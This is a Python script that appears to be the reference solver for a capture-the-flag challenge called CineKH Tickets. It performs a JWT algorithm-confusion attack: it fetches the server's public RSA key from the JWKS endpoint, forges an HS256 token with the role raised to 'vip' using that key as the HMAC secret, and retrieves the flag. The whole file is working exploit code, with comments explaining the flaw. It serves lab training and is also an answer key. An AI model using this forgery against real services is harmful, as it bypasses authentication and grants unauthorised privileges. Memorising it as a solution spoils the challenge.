#!/usr/bin/env python3
"""Reference solver for CineKH Tickets (RS256 -> HS256 key confusion).

1. Log in as the demo user to get a normal, legitimately-signed RS256
   token (role: user).
2. Fetch the realm's public signing key from its JWKS endpoint -- it's
   meant to be public, that's the whole point of asymmetric signing.
3. Forge a NEW token, same claims but role: vip, signed HS256 using the
   public key's PEM text as the HMAC secret.
4. The server's verifier accepts both algorithms against that same PEM
   string, so it treats "I know this public string" as equivalent proof
   to "I hold the private key". It isn't.

Usage:
    python3 solve.py http://localhost:5002
"""
import base64
import hashlib
import hmac
import json
import sys

import jwt
import requests

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:5002"


def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def forge_hs256(claims: dict, secret: str) -> str:
    # Built by hand rather than via jwt.encode(): modern PyJWT refuses to
    # treat a PEM/ASN.1-shaped string as an HMAC key specifically to block
    # this attack. Plenty of real verifiers don't get that check for free.
    header = {"alg": "HS256", "typ": "JWT"}
    header_b64 = b64url(json.dumps(header, separators=(",", ":")).encode())
    payload_b64 = b64url(json.dumps(claims, separators=(",", ":")).encode())
    signing_input = f"{header_b64}.{payload_b64}".encode()
    sig = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    return f"{header_b64}.{payload_b64}.{b64url(sig)}"


def rsa_pem_from_jwks(jwks: dict) -> str:
    """Rebuild a PEM public key from the JWKS RSA components (n, e)."""
    import base64

    from cryptography.hazmat.primitives.asymmetric import rsa
    from cryptography.hazmat.primitives import serialization

    def b64url_to_int(s: str) -> int:
        pad = "=" * (-len(s) % 4)
        return int.from_bytes(base64.urlsafe_b64decode(s + pad), "big")

    key = jwks["keys"][0]
    n = b64url_to_int(key["n"])
    e = b64url_to_int(key["e"])
    pub_numbers = rsa.RSAPublicNumbers(e, n)
    pub_key = pub_numbers.public_key()
    pem = pub_key.public_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PublicFormat.SubjectPublicKeyInfo,
    )
    return pem.decode()


def main():
    session = requests.Session()

    print("[*] Logging in as demo user...")
    r = session.post(f"{BASE}/api/login", json={"username": "moviefan", "password": "popcorn123"})
    r.raise_for_status()
    real_token = r.json()["access_token"]
    claims = jwt.decode(real_token, options={"verify_signature": False})
    print("[+] Real token claims:", claims)

    print("[*] Fetching JWKS (the realm's PUBLIC signing key)...")
    r = session.get(f"{BASE}/realms/cinekh/protocol/openid-connect/certs")
    r.raise_for_status()
    pub_pem = rsa_pem_from_jwks(r.json())
    print(pub_pem)

    print("[*] Forging an HS256 token, signed with the public key as the HMAC secret...")
    forged_claims = dict(claims)
    forged_claims["role"] = "vip"
    forged = forge_hs256(forged_claims, pub_pem)
    print("[+] Forged token:", forged)

    print("[*] Calling /api/vip-screening with the forged token...")
    r = session.get(f"{BASE}/api/vip-screening", headers={"Authorization": f"Bearer {forged}"})
    print(r.status_code, r.json())
    if r.ok:
        print("\n[SUCCESS] flag:", r.json()["flag"])
    else:
        raise SystemExit("[-] exploit failed")


if __name__ == "__main__":
    main()
